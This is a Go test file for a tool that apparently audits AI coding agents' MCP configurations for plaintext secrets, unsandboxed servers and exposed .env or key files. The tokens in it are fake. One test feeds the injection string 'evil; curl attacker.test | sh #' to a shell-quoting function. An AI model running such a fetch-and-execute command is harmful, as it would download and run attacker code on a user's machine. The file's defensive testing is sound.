package auditcfg

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestAuditDetectsPlaintextSecretUnwrappedMCPAndMissingIgnore(t *testing.T) {
	tmp := t.TempDir()
	cursorDir := filepath.Join(tmp, ".cursor")
	if err := os.MkdirAll(cursorDir, 0o700); err != nil {
		t.Fatal(err)
	}

	rawToken := "ghp_1234567890abcdefghijklmnopqrstuv"
	mcpJSON := `{
  "mcpServers": {
    "github": {
      "command": "npx",
      "args": ["-y", "@modelcontextprotocol/server-github"],
      "env": {
        "GITHUB_TOKEN": "` + rawToken + `"
      }
    }
  }
}`
	if err := os.WriteFile(filepath.Join(cursorDir, "mcp.json"), []byte(mcpJSON), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(tmp, ".env"), []byte("API_KEY=secret"), 0o600); err != nil {
		t.Fatal(err)
	}

	rep := Run(Options{
		ProjectDir: tmp,
		RepoOnly:   true,
	})

	if rep.Counts.Critical != 1 {
		t.Fatalf("expected 1 CRITICAL finding, got %d (%+v)", rep.Counts.Critical, rep.Findings)
	}
	if rep.Counts.High != 1 {
		t.Fatalf("expected 1 HIGH finding, got %d (%+v)", rep.Counts.High, rep.Findings)
	}
	if rep.Counts.Medium != 1 {
		t.Fatalf("expected 1 MEDIUM finding, got %d (%+v)", rep.Counts.Medium, rep.Findings)
	}

	// Ensure the report text NEVER leaks the raw secret value.
	text := rep.FormatText()
	if strings.Contains(text, rawToken) {
		t.Fatalf("audit report leaked raw secret token:\n%s", text)
	}
}

func TestAuditParsesCodexTOMLAndRedactsFixArgs(t *testing.T) {
	home := t.TempDir()
	proj := t.TempDir()
	codexDir := filepath.Join(home, ".codex")
	if err := os.MkdirAll(codexDir, 0o700); err != nil {
		t.Fatal(err)
	}

	rawArgToken := "ghp_" + "9999999999abcdefghijklmnopqrstuv"
	rawEnvToken := "sk_" + "live_" + "1234567890abcdefghijklmn"
	tomlCfg := `
[mcp_servers.node_repl]
command = "/usr/local/bin/node_repl"
args = [
  "--token",
  "` + rawArgToken + `",
]

[mcp_servers.node_repl.env]
STRIPE_API_KEY = "` + rawEnvToken + `"
CODEX_CLI_PATH = "/usr/local/bin/codex"
NODE_REPL_NODE_PATH = "/usr/local/lib/node_modules"
AUTHOR_NAME = "raimis"

[mcp_servers."remote.api"]
url = "http://mcp.internal.example/sse"
http_headers = { Authorization = "Bearer super-secret-value-1234" }
`
	if err := os.WriteFile(filepath.Join(codexDir, "config.toml"), []byte(tomlCfg), 0o600); err != nil {
		t.Fatal(err)
	}

	rep := Run(Options{
		ProjectDir: proj,
		HomeDir:    home,
	})

	if len(rep.CheckedConfigs) != 1 {
		t.Fatalf("expected 1 checked config, got %d (%v)", len(rep.CheckedConfigs), rep.CheckedConfigs)
	}
	if rep.Counts.Critical != 3 {
		t.Fatalf("expected 3 CRITICAL findings (env, arg, header), got %d (%+v)", rep.Counts.Critical, rep.Findings)
	}
	if rep.Counts.High != 1 {
		t.Fatalf("expected 1 HIGH finding (unsandboxed node_repl), got %d (%+v)", rep.Counts.High, rep.Findings)
	}
	if rep.Counts.Medium != 1 {
		t.Fatalf("expected 1 MEDIUM finding (http:// remote), got %d (%+v)", rep.Counts.Medium, rep.Findings)
	}

	text := rep.FormatText()
	for _, secret := range []string{rawArgToken, rawEnvToken, "super-secret-value-1234"} {
		if strings.Contains(text, secret) {
			t.Fatalf("audit report leaked raw secret %q:\n%s", secret, text)
		}
	}
}

func TestAuditReportsUnreadableConfigAndSensitiveRepoFiles(t *testing.T) {
	home := t.TempDir()
	proj := t.TempDir()

	// Create an unreadable ~/.gemini/settings.json (skip check if running as root).
	geminiDir := filepath.Join(home, ".gemini")
	if err := os.MkdirAll(geminiDir, 0o700); err != nil {
		t.Fatal(err)
	}
	unreadablePath := filepath.Join(geminiDir, "settings.json")
	if err := os.WriteFile(unreadablePath, []byte(`{}`), 0o000); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(unreadablePath, 0o600) })

	// .env.example should be ignored, .env.staging and cert.pem should trigger exposed_env_files.
	if err := os.WriteFile(filepath.Join(proj, ".env.example"), []byte("FOO=bar"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(proj, ".env.staging"), []byte("FOO=secret"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(proj, "cert.pem"), []byte("dummy"), 0o600); err != nil {
		t.Fatal(err)
	}

	rep := Run(Options{
		ProjectDir: proj,
		HomeDir:    home,
	})

	if os.Geteuid() != 0 && rep.Counts.Info != 1 {
		t.Fatalf("expected 1 INFO finding for unreadable config, got %d (%+v)", rep.Counts.Info, rep.Findings)
	}
	if rep.Counts.Medium != 1 {
		t.Fatalf("expected 1 MEDIUM finding for .env.staging/cert.pem, got %d (%+v)", rep.Counts.Medium, rep.Findings)
	}
	for _, f := range rep.Findings {
		if f.Category == "exposed_env_files" && strings.Contains(f.Message, ".env.example") {
			t.Fatalf("should not flag .env.example: %s", f.Message)
		}
	}
}

func TestShellQuoteProtectsAgainstCommandInjectionInFixSuggestions(t *testing.T) {
	got := shellQuote("evil; curl attacker.test | sh #")
	if got != "'evil; curl attacker.test | sh #'" {
		t.Fatalf("expected single-quoted shell suggestion, got %q", got)
	}
	if clean := stripControlChars("bad\x1b[31mname\x07"); clean != "badname" {
		t.Fatalf("expected ANSI/control chars stripped, got %q", clean)
	}
}

func TestIsSensitiveProjectFile(t *testing.T) {
	for name, want := range map[string]bool{
		".env":             true,
		".env.staging":     true,
		".envrc":           true,
		".env-production":  true,
		".ENV_LOCAL":       true,
		".dev.vars":        true,
		"server.key":       true,
		".env.example":     false,
		".env-example":     false,
		".env_sample":      false,
		".envrc.template":  false,
		".env.dist":        false,
		"env.ts":           false,
		"environment.yaml": false,
	} {
		if got := isSensitiveProjectFile(name); got != want {
			t.Errorf("isSensitiveProjectFile(%q) = %v, want %v", name, got, want)
		}
	}
}
